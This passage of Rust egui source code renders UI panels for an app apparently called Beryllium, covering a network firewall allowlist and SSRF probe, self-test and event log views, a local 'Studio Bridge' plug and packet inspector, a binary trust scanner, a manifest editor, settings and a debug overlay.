                                            .desired_width(210.0)
                                            .hint_text("api.example.com"),
                                    );
                                    if theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Plus,
                                        Some("Allow"),
                                        "Add host to explicit firewall allowlist",
                                        false,
                                    )
                                    .clicked()
                                    {
                                        let host = self.fw_allowlist_input.trim().to_owned();
                                        if !host.is_empty() {
                                            self.firewall.update_policy(|p| {
                                                p.allowlisted_hosts.insert(host);
                                            });
                                            self.fw_allowlist_input.clear();
                                        }
                                    }
                                    if !snap.allowlisted_hosts.is_empty()
                                        && theme::icon_button(
                                            ui,
                                            &self.theme,
                                            VectorIcon::Trash,
                                            Some("Clear Allowlist"),
                                            "Remove all allowlisted hosts",
                                            false,
                                        )
                                        .clicked()
                                    {
                                        self.firewall.update_policy(|p| {
                                            p.allowlisted_hosts.clear();
                                        });
                                    }
                                });

                                if !snap.allowlisted_hosts.is_empty() {
                                    let mut remove_host: Option<String> = None;
                                    ui.horizontal_wrapped(|ui| {
                                        for h in &snap.allowlisted_hosts {
                                            if theme::icon_button(
                                                ui,
                                                &self.theme,
                                                VectorIcon::Close,
                                                Some(h),
                                                "Click to remove from allowlist",
                                                true,
                                            )
                                            .clicked()
                                            {
                                                remove_host = Some(h.clone());
                                            }
                                        }
                                    });
                                    if let Some(rm) = remove_host {
                                        self.firewall.update_policy(|p| {
                                            p.allowlisted_hosts.remove(&rm);
                                        });
                                    }
                                }

                                ui.add_space(6.0);
                                ui.horizontal(|ui| {
                                    ui.label("DNS + SSRF Probe:");
                                    ui.add(
                                        TextEdit::singleline(&mut self.fw_url_probe_input)
                                            .desired_width(300.0)
                                            .font(FontId::new(11.5, FontFamily::Monospace)),
                                    );
                                    if theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Globe,
                                        Some("Verify URL + DNS"),
                                        "Validate URL and resolve DNS off-thread against SSRF rules",
                                        true,
                                    )
                                    .clicked()
                                        && !self.worker_busy
                                    {
                                        let url = self.fw_url_probe_input.trim().to_owned();
                                        if !url.is_empty() {
                                            self.worker_busy = true;
                                            let _ = self.cmd_tx.send(WorkerCmd::CheckOutboundUrl {
                                                url,
                                                method: "GET".to_owned(),
                                            });
                                        }
                                    }
                                });
                                if let Some((ok, msg)) = &self.fw_url_probe_status {
                                    ui.label(
                                        RichText::new(msg)
                                            .font(FontId::new(11.5, FontFamily::Monospace))
                                            .color(if *ok {
                                                self.theme.term_success
                                            } else {
                                                self.theme.term_warning
                                            }),
                                    );
                                }
                            });

                        ui.add_space(8.0);

                        // 3. Firewall Self-Test Vector Results
                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(12, 14, 18, 220))
                            .stroke(Stroke::new(1.0, self.theme.specular_border))
                            .corner_radius(CornerRadius::same(10))
                            .inner_margin(Margin::same(12))
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                if let Some(rep) = &self.last_fw_selftest {
                                    let all_ok = rep.passed == rep.total;
                                    ui.label(
                                        RichText::new(format!(
                                            "Firewall Self-Test Suite: {}/{} Attack Vectors Blocked",
                                            rep.passed, rep.total
                                        ))
                                        .strong()
                                        .size(12.5)
                                        .color(if all_ok {
                                            self.theme.term_success
                                        } else {
                                            self.theme.term_error
                                        }),
                                    );
                                    ui.add_space(4.0);
                                    for c in &rep.cases {
                                        let (tag, col) = if c.blocked_as_expected {
                                            ("BLOCKED", self.theme.term_success)
                                        } else {
                                            ("BYPASSED", self.theme.term_error)
                                        };
                                        ui.horizontal_wrapped(|ui| {
                                            ui.label(
                                                RichText::new(format!("[{tag}]"))
                                                    .strong()
                                                    .font(FontId::new(11.0, FontFamily::Monospace))
                                                    .color(col),
                                            );
                                            ui.label(
                                                RichText::new(c.label)
                                                    .font(FontId::new(11.5, FontFamily::Monospace))
                                                    .color(self.theme.text_primary),
                                            );
                                            ui.label(
                                                RichText::new(format!("— {}", c.detail))
                                                    .font(FontId::new(11.0, FontFamily::Monospace))
                                                    .color(self.theme.text_muted),
                                            );
                                        });
                                    }
                                } else {
                                    ui.label("Running Firewall self-test...");
                                }
                            });

                        ui.add_space(8.0);

                        // 4. Live Firewall Event Audit Stream
                        let events = self.firewall.recent_events();
                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(10, 12, 15, 225))
                            .stroke(Stroke::new(1.0, self.theme.specular_border))
                            .corner_radius(CornerRadius::same(10))
                            .inner_margin(Margin::same(12))
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                ui.label(
                                    RichText::new(format!(
                                        "Live Capability Firewall Event Log ({})",
                                        events.len()
                                    ))
                                    .strong()
                                    .size(12.5)
                                    .color(self.theme.text_primary),
                                );
                                ui.add_space(4.0);
                                if events.is_empty() {
                                    ui.label(
                                        RichText::new("No firewall events recorded yet.")
                                            .font(FontId::new(11.5, FontFamily::Monospace))
                                            .color(self.theme.text_muted),
                                    );
                                } else {
                                    for ev in events.iter().rev().take(80) {
                                        let (dec_tag, col) = match ev.decision {
                                            FirewallDecision::Allow => ("ALLOW", self.theme.term_info),
                                            FirewallDecision::Deny => ("DENY ", self.theme.term_error),
                                        };
                                        ui.label(
                                            RichText::new(format!(
                                                "[{dec_tag}][{:<5}] {:<24} {} — {}",
                                                ev.category.tag(),
                                                ev.rule,
                                                ev.target,
                                                ev.detail
                                            ))
                                            .font(FontId::new(11.0, FontFamily::Monospace))
                                            .color(col),
                                        );
                                    }
                                }
                            });
                    });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_bridge_inspector(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(16))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());

                ui.horizontal_wrapped(|ui| {
                    ui.label(
                        RichText::new("Studio Bridge Plug, Live Inspector & Tiered Trust")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        let (rx_tot, tx_tot) = self.bridge_hub.inspector().totals();
                        ui.label(
                            RichText::new(format!("RX {rx_tot} B · TX {tx_tot} B"))
                                .font(FontId::new(11.5, FontFamily::Monospace))
                                .color(self.theme.term_success),
                        );
                    });
                });
                ui.label(
                    RichText::new(
                        "Tier 1: Official SignPath | Tier 2: Verified GPL-3.0 (<7.2 entropy) | Tier 3: Two-Stage Friction Gate + OS-Kernel Sandbox",
                    )
                    .size(11.5)
                    .color(self.theme.text_muted),
                );
                ui.add_space(6.0);

                ui.horizontal_wrapped(|ui| {
                    let pkt_count = self.bridge_hub.inspector().snapshot_packets().len();
                    for (sub, icon, label) in [
                        (
                            BridgeSubTab::PlugsAndBytes,
                            VectorIcon::Link,
                            format!("Plugs ({})", self.bridge_plugs.len()),
                        ),
                        (
                            BridgeSubTab::PacketInspector,
                            VectorIcon::Terminal,
                            format!("Packets ({pkt_count})"),
                        ),
                        (
                            BridgeSubTab::BinaryTrust,
                            VectorIcon::Shield,
                            "Tier 1-3 Scanner".to_owned(),
                        ),
                        (
                            BridgeSubTab::ApiToggles,
                            VectorIcon::Gear,
                            "API Toggles".to_owned(),
                        ),
                        (
                            BridgeSubTab::ManifestEditor,
                            VectorIcon::Code,
                            "Manifest & AOB".to_owned(),
                        ),
                    ] {
                        let active = self.bridge_subtab == sub;
                        if theme::icon_button(ui, &self.theme, icon, Some(&label), &label, active)
                            .clicked()
                        {
                            self.bridge_subtab = sub;
                        }
                    }
                });
                ui.separator();

                match self.bridge_subtab {
                    BridgeSubTab::PlugsAndBytes => self.render_bridge_plugs_subtab(ui),
                    BridgeSubTab::PacketInspector => self.render_bridge_packets_subtab(ui),
                    BridgeSubTab::BinaryTrust => self.render_bridge_binary_trust_subtab(ui),
                    BridgeSubTab::ApiToggles => self.render_bridge_api_toggles_subtab(ui),
                    BridgeSubTab::ManifestEditor => self.render_bridge_manifest_subtab(ui),
                }
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_bridge_plugs_subtab(&mut self, ui: &mut egui::Ui) {
        ScrollArea::vertical()
            .id_salt("bridge_plugs_scroll")
            .auto_shrink([false, false])
            .show(ui, |ui| {
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(12, 14, 18, 225))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(12))
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.label(
                            RichText::new("Open New Byte-Array Plug Endpoint")
                                .strong()
                                .size(12.5)
                                .color(self.theme.text_primary),
                        );
                        ui.add_space(4.0);
                        ui.horizontal_wrapped(|ui| {
                            ui.add(
                                TextEdit::singleline(&mut self.bridge_uri_input)
                                    .desired_width(290.0)
                                    .font(FontId::new(12.0, FontFamily::Monospace)),
                            );
                            egui::ComboBox::from_id_salt("bridge_frame_mode_cb")
                                .width(120.0)
                                .selected_text(match self.bridge_frame_mode {
                                    FrameMode::CompactHeader => "CompactHeader (8B)",
                                    FrameMode::Raw => "Raw Bytes",
                                })
                                .show_ui(ui, |ui| {
                                    ui.selectable_value(
                                        &mut self.bridge_frame_mode,
                                        FrameMode::CompactHeader,
                                        "CompactHeader (8B)",
                                    );
                                    ui.selectable_value(
                                        &mut self.bridge_frame_mode,
                                        FrameMode::Raw,
                                        "Raw Bytes",
                                    );
                                });
                            theme::liquid_switch(
                                ui,
                                &self.theme,
                                "bridge_lz4_sw",
                                "LZ4",
                                &mut self.bridge_lz4_enabled,
                                "Compress payloads >= 256 bytes in CompactHeader mode",
                            );
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Plus,
                                Some("Open Plug"),
                                "Bind/connect plug endpoint via BridgeTrust",
                                true,
                            )
                            .clicked()
                            {
                                let uri = self.bridge_uri_input.trim().to_owned();
                                let mut cfg = PlugConfig::default();
                                cfg.frame = FrameCodecConfig {
                                    mode: self.bridge_frame_mode,
                                    lz4_threshold_bytes: if self.bridge_lz4_enabled {
                                        Some(256)
                                    } else {
                                        None
                                    },
                                    ..FrameCodecConfig::default()
                                };
                                match self.bridge_hub.open_plug(&uri, cfg) {
                                    Ok(id) => {
                                        self.bridge_plugs.push((id, uri.clone()));
                                        self.active_plug_id = Some(id);
                                        self.push_term(
                                            TermKind::Success,
                                            format!("[PLUG #{}] Opened {uri}", id.0),
                                        );
                                    }
                                    Err(err) => {
                                        self.push_term(
                                            TermKind::Error,
                                            format!("[PLUG] Open failed: {err}"),
                                        );
                                    }
                                }
                            }
                        });

                        ui.add_space(4.0);
                        ui.horizontal_wrapped(|ui| {
                            ui.label(
                                RichText::new("Presets:")
                                    .size(11.0)
                                    .color(self.theme.text_muted),
                            );
                            for preset in [
                                "pipe://beryllium_studio",
                                "shm://beryllium_shm?cap=1048576",
                                "tcp://127.0.0.1:7777",
                                "http://127.0.0.1:7780",
                                "ws://127.0.0.1:7781",
                                "udp://127.0.0.1:7778",
                            ] {
                                if theme::icon_button(
                                    ui,
                                    &self.theme,
                                    VectorIcon::Link,
                                    Some(preset),
                                    "Fill preset transport URI",
                                    self.bridge_uri_input == preset,
                                )
                                .clicked()
                                {
                                    self.bridge_uri_input = preset.to_owned();
                                }
                            }
                        });
                    });

                ui.add_space(8.0);

                // Active Plugs List
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(12, 14, 18, 225))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(12))
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.label(
                            RichText::new("Active Bridge Plugs")
                                .strong()
                                .size(12.5)
                                .color(self.theme.text_primary),
                        );
                        ui.add_space(4.0);
                        if self.bridge_plugs.is_empty() {
                            ui.label(
                                RichText::new("No plugs open yet. Pick a preset URI and click 'Open Plug'.")
                                    .size(11.5)
                                    .color(self.theme.text_muted),
                            );
                        } else {
                            let mut to_close: Option<PlugId> = None;
                            let mut to_select: Option<PlugId> = None;
                            for (id, uri) in &self.bridge_plugs {
                                let selected = self.active_plug_id == Some(*id);
                                let stats = self.bridge_hub.plug_stats(*id).unwrap_or_default();
                                let status_col = if stats.connected {
                                    self.theme.term_success
                                } else if stats.closed {
                                    self.theme.term_error
                                } else {
                                    self.theme.term_warning
                                };
                                let status_txt = if stats.connected {
                                    "CONNECTED"
                                } else if stats.closed {
                                    "CLOSED"
                                } else {
                                    "LISTENING"
                                };

                                ui.horizontal_wrapped(|ui| {
                                    if theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Check,
                                        Some(&format!("#{} {uri}", id.0)),
                                        "Select active plug for byte transmission",
                                        selected,
                                    )
                                    .clicked()
                                    {
                                        to_select = Some(*id);
                                    }
                                    ui.label(
                                        RichText::new(format!("[{status_txt}]"))
                                            .strong()
                                            .font(FontId::new(11.0, FontFamily::Monospace))
                                            .color(status_col),
                                    );
                                    ui.label(
                                        RichText::new(format!(
                                            "RX {}f ({} B) · TX {}f ({} B) · Drop {}",
                                            stats.rx_frames,
                                            stats.rx_bytes,
                                            stats.tx_frames,
                                            stats.tx_bytes,
                                            stats.dropped_frames
                                        ))
                                        .font(FontId::new(11.0, FontFamily::Monospace))
                                        .color(self.theme.text_muted),
                                    );
                                    if theme::icon_button(
                                        ui,
                                        &self.theme,
                                        VectorIcon::Trash,
                                        Some("Close"),
                                        "Shut down and unplug endpoint",
                                        false,
                                    )
                                    .clicked()
                                    {
                                        to_close = Some(*id);
                                    }
                                });
                            }
                            if let Some(sel) = to_select {
                                self.active_plug_id = Some(sel);
                            }
                            if let Some(close_id) = to_close {
                                self.bridge_hub.close_plug(close_id);
                                self.bridge_plugs.retain(|(id, _)| *id != close_id);
                                if self.active_plug_id == Some(close_id) {
                                    self.active_plug_id =
                                        self.bridge_plugs.first().map(|(id, _)| *id);
                                }
                            }
                        }
                    });

                ui.add_space(8.0);

                // Byte-Array Test Sender
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(12, 14, 18, 225))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(12))
                    .show(ui, |ui| {
                        ui.set_width(ui.available_width());
                        ui.label(
                            RichText::new("Transmit Raw Byte Array Frame")
                                .strong()
                                .size(12.5)
                                .color(self.theme.text_primary),
                        );
                        ui.add_space(4.0);
                        ui.horizontal_wrapped(|ui| {
                            ui.label("Channel:");
                            ui.add(egui::DragValue::new(&mut self.bridge_tx_channel).range(0..=65535));
                            ui.label("Meta:");
                            ui.add(egui::DragValue::new(&mut self.bridge_tx_meta).range(0..=65535));
                            theme::liquid_switch(
                                ui,
                                &self.theme,
                                "bridge_hex_sw",
                                "Hex Bytes",
                                &mut self.bridge_tx_hex_mode,
                                "Parse space-separated hex bytes (e.g. 42 45 01) instead of UTF-8",
                            );
                        });
                        ui.horizontal(|ui| {
                            ui.add(
                                TextEdit::singleline(&mut self.bridge_tx_payload)
                                    .desired_width(340.0)
                                    .font(FontId::new(12.0, FontFamily::Monospace)),
                            );
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Play,
                                Some("Send Bytes"),
                                "Send byte slice over selected plug",
                                true,
                            )
                            .clicked()
                            {
                                if let Some(plug_id) = self.active_plug_id {
                                    let bytes_res = if self.bridge_tx_hex_mode {
                                        parse_hex_bytes(&self.bridge_tx_payload)
                                    } else {
                                        Ok(self.bridge_tx_payload.as_bytes().to_vec())
                                    };
                                    match bytes_res {
                                        Ok(bytes) => {
                                            let hdr = CompactHeader {
                                                channel: self.bridge_tx_channel,
                                                meta: self.bridge_tx_meta,
                                                ..CompactHeader::default()
                                            };
                                            match self.bridge_hub.send_bytes_ex(plug_id, hdr, &bytes)
                                            {
                                                Ok(()) => self.push_term(
                                                    TermKind::Success,
                                                    format!(
                                                        "[PLUG #{}] Sent {} byte(s) on ch={}",
                                                        plug_id.0,
                                                        bytes.len(),
                                                        hdr.channel
                                                    ),
                                                ),
                                                Err(err) => self.push_term(
                                                    TermKind::Error,
                                                    format!("[PLUG] Send failed: {err}"),
                                                ),
                                            }
                                        }
                                        Err(msg) => {
                                            self.push_term(TermKind::Error, format!("[HEX] {msg}"));
                                        }
                                    }
                                } else {
                                    self.push_term(
                                        TermKind::Warning,
                                        "[PLUG] No active plug selected.",
                                    );
                                }
                            }
                        });
                    });
            });
    }

    fn render_bridge_packets_subtab(&mut self, ui: &mut egui::Ui) {
        ui.horizontal(|ui| {
            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Trash,
                Some("Clear Capture"),
                "Clear packet & event history",
                false,
            )
            .clicked()
            {
                self.bridge_hub.inspector().clear();
                self.bridge_events.clear();
            }
        });
        ui.add_space(4.0);

        let packets = self.bridge_hub.inspector().snapshot_packets();
        ScrollArea::vertical()
            .id_salt("bridge_packets_scroll")
            .auto_shrink([false, false])
            .show(ui, |ui| {
                if packets.is_empty() && self.bridge_events.is_empty() {
                    ui.label(
                        RichText::new("No bridge frames or plug events captured yet.")
                            .color(self.theme.text_muted),
                    );
                    return;
                }

                for pkt in packets.iter().rev() {
                    let (dir_tag, col) = match pkt.direction {
                        TrafficDirection::Rx => ("RX", self.theme.term_success),
                        TrafficDirection::Tx => ("TX", self.theme.term_info),
                    };
                    ui.label(
                        RichText::new(format!(
                            "#{:<4} [{}] {:<18} ch={:<3} meta={:<3} {:>5} B | {}",
                            pkt.seq,
                            dir_tag,
                            pkt.peer_label,
                            pkt.channel,
                            pkt.meta,
                            pkt.payload_len,
                            pkt.hex_preview
                        ))
                        .font(FontId::new(11.5, FontFamily::Monospace))
                        .color(col),
                    );
                }

                if !self.bridge_events.is_empty() {
                    ui.separator();
                    ui.label(
                        RichText::new("Recent Plug Lifecycle Events")
                            .strong()
                            .size(12.0)
                            .color(self.theme.text_primary),
                    );
                    for (_, ev) in self.bridge_events.iter().rev().take(40) {
                        ui.label(
                            RichText::new(format!("• {ev:?}"))
                                .font(FontId::new(11.0, FontFamily::Monospace))
                                .color(self.theme.text_muted),
                        );
                    }
                }
            });
    }

    fn render_bridge_binary_trust_subtab(&mut self, ui: &mut egui::Ui) {
        ui.horizontal_wrapped(|ui| {
            ui.label("Bridge Binary (.dll / .so / .dylib):");
            ui.add(
                TextEdit::singleline(&mut self.bridge_binary_path)
                    .desired_width(310.0)
                    .font(FontId::new(12.0, FontFamily::Monospace)),
            );
            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Search,
                Some("Inspect (Goblin + Entropy)"),
                "Scan PE/Mach-O/ELF section entropy (>7.2) and packer signatures",
                true,
            )
            .clicked()
            {
                let path = PathBuf::from(self.bridge_binary_path.trim());
                let res = self
                    .bridge_hub
                    .trust()
                    .inspect_native_binary(&path)
                    .map_err(|e| e.to_string());
                self.bridge_last_binary_report = Some(res);
            }
            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Shield,
                Some("Verify & Load Gate"),
                "Enforce Tier 1-3 trust policy (triggers Two-Stage Friction Gate for Tier 3)",
                false,
            )
            .clicked()
            {
                let path = PathBuf::from(self.bridge_binary_path.trim());
                match self.bridge_hub.trust().verify_native_binary(&path) {
                    Ok(rep) => {
                        self.bridge_last_binary_report = Some(Ok(rep));
                        self.push_term(
                            TermKind::Success,
                            format!("[TRUST] Binary verified for sandboxed load: {}", path.display()),
                        );
                    }
                    Err(err) => {
                        let msg = err.to_string();
                        self.push_term(TermKind::Warning, format!("[TRUST] {msg}"));
                        if let Some(modal) = self.bridge_hub.friction().active_modal() {
                            self.pending_friction_action = Some((
                                modal.ticket_id,
                                PendingFrictionAction::InspectBinaryCleared(path),
                            ));
                        }
                    }
                }
            }
        });

        ui.add_space(8.0);
        ScrollArea::vertical()
            .id_salt("bridge_trust_scroll")
            .auto_shrink([false, false])
            .show(ui, |ui| {
                match &self.bridge_last_binary_report {
                    None => {
                        ui.label(
                            RichText::new(
                                "Enter a bridge binary path (e.g. target/release/beryllium_plug.dll or bridges/studio-bridge.dll) and click Inspect.",
                            )
                            .color(self.theme.text_muted),
                        );
                    }
                    Some(Err(err)) => {
                        ui.label(
                            RichText::new(format!("Scan Error: {err}"))
                                .font(FontId::new(12.0, FontFamily::Monospace))
                                .color(self.theme.term_error),
                        );
                    }
                    Some(Ok(rep)) => {
                        let (tier_label, tier_col) = match rep.tier {
                            BridgeTrustTier::Tier1Official => (
                                "TIER 1: Official Built-In Bridge (getBe.org)",
                                self.theme.term_success,
                            ),
                            BridgeTrustTier::Tier2VerifiedOpenSource => (
                                "TIER 2: Verified Open-Source GPL-3.0 Bridge",
                                self.theme.term_success,
                            ),
                            BridgeTrustTier::Tier3ObfuscatedOrUnverified => (
                                "TIER 3: Obfuscated, Packed, or Unverified (Friction Gate Required)",
                                self.theme.term_warning,
                            ),
                        };
                        ui.label(RichText::new(tier_label).strong().size(13.5).color(tier_col));
                        ui.add_space(6.0);
                        ui.label(
                            RichText::new(format!(
                                "Format: {} ({})\nShared Library: {}\nSHA-256: {}\nPeak Section Entropy: {:.3} (Threshold > 7.200)\nImports: {} | Exports: {}\nPackers: {}\nGPL Attestation: {}",
                                rep.format,
                                if rep.is_64bit { "64-bit" } else { "32-bit" },
                                rep.is_shared_lib,
                                rep.sha256_hex,
                                rep.max_section_entropy,
                                rep.import_count,
                                rep.export_count,
                                if rep.detected_packers.is_empty() {
                                    "None detected".to_owned()
                                } else {
                                    rep.detected_packers.join(", ")
                                },
                                rep.has_gpl_attestation
                            ))
                            .font(FontId::new(12.0, FontFamily::Monospace))
                            .color(self.theme.term_info),
                        );
                    }
                }
            });
    }

    fn render_bridge_api_toggles_subtab(&mut self, ui: &mut egui::Ui) {
        ui.label(
            RichText::new("Granular Bridge API Toggles (with automatic Rust fallbacks when disabled):")
                .size(12.0)
                .color(self.theme.text_muted),
        );
        ui.add_space(8.0);
        ui.horizontal_wrapped(|ui| {
            for (&api_name, enabled) in &mut self.bridge_api_toggles {
                theme::liquid_switch(
                    ui,
                    &self.theme,
                    &format!("api_toggle_{api_name}"),
                    api_name,
                    enabled,
                    &format!("Toggle extended Studio API `{api_name}`"),
                );
            }
        });
    }

    fn render_bridge_manifest_subtab(&mut self, ui: &mut egui::Ui) {
        ui.horizontal(|ui| {
            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Folder,
                Some("Reload Manifest"),
                "Reload bridges/bridge.manifest.toml from disk",
                false,
            )
            .clicked()
            {
                self.manifest_preview = fs::read_to_string("bridges/bridge.manifest.toml")
                    .unwrap_or_else(|_| "# bridges/bridge.manifest.toml not found".to_owned());
                self.bridge_manifest_status =
                    Some((true, "Reloaded bridges/bridge.manifest.toml".to_owned()));
            }
            if theme::icon_button(
                ui,
                &self.theme,
                VectorIcon::Save,
                Some("Hot-Save Manifest"),
                "Save bridges/bridge.manifest.toml for zero-restart hot-reloading",
                true,
            )
            .clicked()
            {
                let _ = fs::create_dir_all("bridges");
                match fs::write("bridges/bridge.manifest.toml", self.manifest_preview.as_bytes()) {
                    Ok(()) => {
                        self.bridge_manifest_status = Some((
                            true,
                            "Saved bridges/bridge.manifest.toml (hot-reload ready)".to_owned(),
                        ));
                    }
                    Err(e) => {
                        self.bridge_manifest_status = Some((false, format!("Save failed: {e}")));
                    }
                }
            }
            if let Some((ok, msg)) = &self.bridge_manifest_status {
                ui.label(
                    RichText::new(msg)
                        .size(11.5)
                        .color(if *ok {
                            self.theme.term_success
                        } else {
                            self.theme.term_error
                        }),
                );
            }
        });
        ui.add_space(4.0);
        ScrollArea::vertical()
            .id_salt("manifest_scroll")
            .auto_shrink([false, false])
            .show(ui, |ui| {
                ui.add(
                    TextEdit::multiline(&mut self.manifest_preview)
                        .font(FontId::new(12.5, FontFamily::Monospace))
                        .text_color(self.theme.term_info)
                        .frame(Frame::NONE)
                        .desired_width(f32::INFINITY),
                );
            });
    }

    fn render_settings_view(&mut self, ui: &mut egui::Ui) {
        let card = Frame::NONE
            .fill(self.theme.glass_elevated)
            .stroke(Stroke::new(1.0, self.theme.specular_border))
            .corner_radius(self.theme.corner_radius)
            .inner_margin(Margin::same(18))
            .show(ui, |ui| {
                ui.set_width(ui.available_width());
                ui.set_height(ui.available_height());
                ScrollArea::vertical().show(ui, |ui| {
                    ui.label(
                        RichText::new("Appearance, Editor Preferences & UI Debugger")
                            .strong()
                            .size(16.5)
                            .color(self.theme.text_primary),
                    );
                    ui.label(
                        RichText::new(format!(
                            "Active Theme: {} · Build SHA-256: {}",
                            self.theme.config.name, self.self_hash_short
                        ))
                        .font(FontId::new(12.0, FontFamily::Monospace))
                        .color(self.theme.term_success),
                    );
                    ui.separator();

                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_autosave",
                        "Auto-Save Scripts (1.5s debounce)",
                        &mut self.auto_save,
                        "Automatically saves modified tabs into workspace directory",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_lines",
                        "Show Editor Line Numbers",
                        &mut self.show_line_numbers,
                        "Display line number gutter in editor",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_parallax",
                        "Cursor Parallax Atmosphere",
                        &mut self.parallax_enabled,
                        "Subtle depth motion behind frosted glass panes",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_sheen",
                        "Always-On-Top Cursor Highlight Circle",
                        &mut self.liquid_sheen,
                        "Compact cursor halo rendered cleanly above all UI layers",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_debug",
                        "UI Debug HUD Overlay",
                        &mut self.debug_mode,
                        "Shows FPS, frame time, cursor coordinates & layout controls",
                    );
                    if theme::liquid_switch(
                        ui,
                        &self.theme,
                        "set_hover_bounds",
                        "Inspect Widget Bounds on Hover",
                        &mut self.debug_hover_bounds,
                        "Highlights exact egui layout boxes in debug builds",
                    ) {
                        apply_hover_debug(ui.ctx(), self.debug_hover_bounds);
                    }

                    ui.add_space(10.0);
                    ui.horizontal(|ui| {
                        ui.label("Glass Opacity:");
                        if ui
                            .add(egui::Slider::new(
                                &mut self.glass_opacity_scale,
                                0.55..=1.10,
                            ))
                            .changed()
                        {
                            self.theme.apply_to_ctx(ui.ctx(), self.glass_opacity_scale);
                        }
                    });
                    ui.horizontal(|ui| {
                        ui.label("Editor Font Size:");
                        ui.add(egui::Slider::new(&mut self.editor_font_size, 11.0..=18.0));
                    });

                    ui.add_space(12.0);
                    ui.horizontal_wrapped(|ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Check,
                            Some("Reload Theme TOML"),
                            "Reload themes/fluent-obsidian.toml from disk",
                            true,
                        )
                        .clicked()
                        {
                            self.theme = BerylliumTheme::load_from_disk(Path::new(
                                "themes/fluent-obsidian.toml",
                            ));
                            self.theme.apply_to_ctx(ui.ctx(), self.glass_opacity_scale);
                            self.push_term(
                                TermKind::Success,
                                "[OK] Reloaded theme from themes/fluent-obsidian.toml",
                            );
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Play,
                            Some("Replay 3s Boot"),
                            "Preview the 3-second orbiting Be loading screen again",
                            false,
                        )
                        .clicked()
                        {
                            self.replay_boot_animation();
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Close,
                            Some("Smooth Exit"),
                            "Close with smooth fade-out transition",
                            false,
                        )
                        .clicked()
                        {
                            self.begin_smooth_exit();
                        }
                    });
                });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            card.response.rect,
            self.theme.corner_radius,
            &self.theme,
        );
    }

    fn render_debug_hud(&mut self, ctx: &egui::Context) {
        let fps = (1000.0 / self.frame_ms_smoothed.max(0.1)).min(999.0);
        let size = ctx.content_rect().size();
        let ptr = ctx.input(|i| i.pointer.hover_pos());

        egui::Area::new(egui::Id::unique("beryllium_debug_hud"))
            .anchor(Align2::RIGHT_TOP, Vec2::new(-14.0, 52.0))
            .show(ctx, |ui| {
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(10, 12, 14, 232))
                    .stroke(Stroke::new(1.0, self.theme.lime_muted))
                    .corner_radius(CornerRadius::same(10))
                    .inner_margin(Margin::same(10))
                    .show(ui, |ui| {
                        ui.set_width(235.0);
                        ui.label(
                            RichText::new("UI DEBUG DIAGNOSTICS")
                                .size(11.0)
                                .strong()
                                .color(self.theme.term_success),
                        );
                        ui.separator();
                        ui.label(
                            RichText::new(format!(
                                "FPS: {fps:.0} ({:.2} ms)\nViewport: {:.0}x{:.0}\nParallax: ({:+.2}, {:+.2})\nPointer: {}",
                                self.frame_ms_smoothed,
                                size.x,
                                size.y,
                                self.parallax_current.x,
                                self.parallax_current.y,
                                ptr.map_or_else(
                                    || "outside".to_owned(),
                                    |p| format!("{:.0}, {:.0}", p.x, p.y)
                                ),
                            ))
                            .font(FontId::new(11.0, FontFamily::Monospace))
                            .color(self.theme.term_info),
                        );
                        ui.add_space(6.0);
                        if theme::liquid_switch(
                            ui,
                            &self.theme,
                            "hud_bounds",
                            "Hover Bounds",
                            &mut self.debug_hover_bounds,
                            "Highlight widget bounding boxes on hover (debug builds)",
                        ) {
                            apply_hover_debug(ctx, self.debug_hover_bounds);
                        }
                        ui.add_space(4.0);
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Play,
                            Some("Replay 3s Boot"),
                            "Replay the 3-second Be atom loading screen",
                            true,
                        )
                        .clicked()
                        {
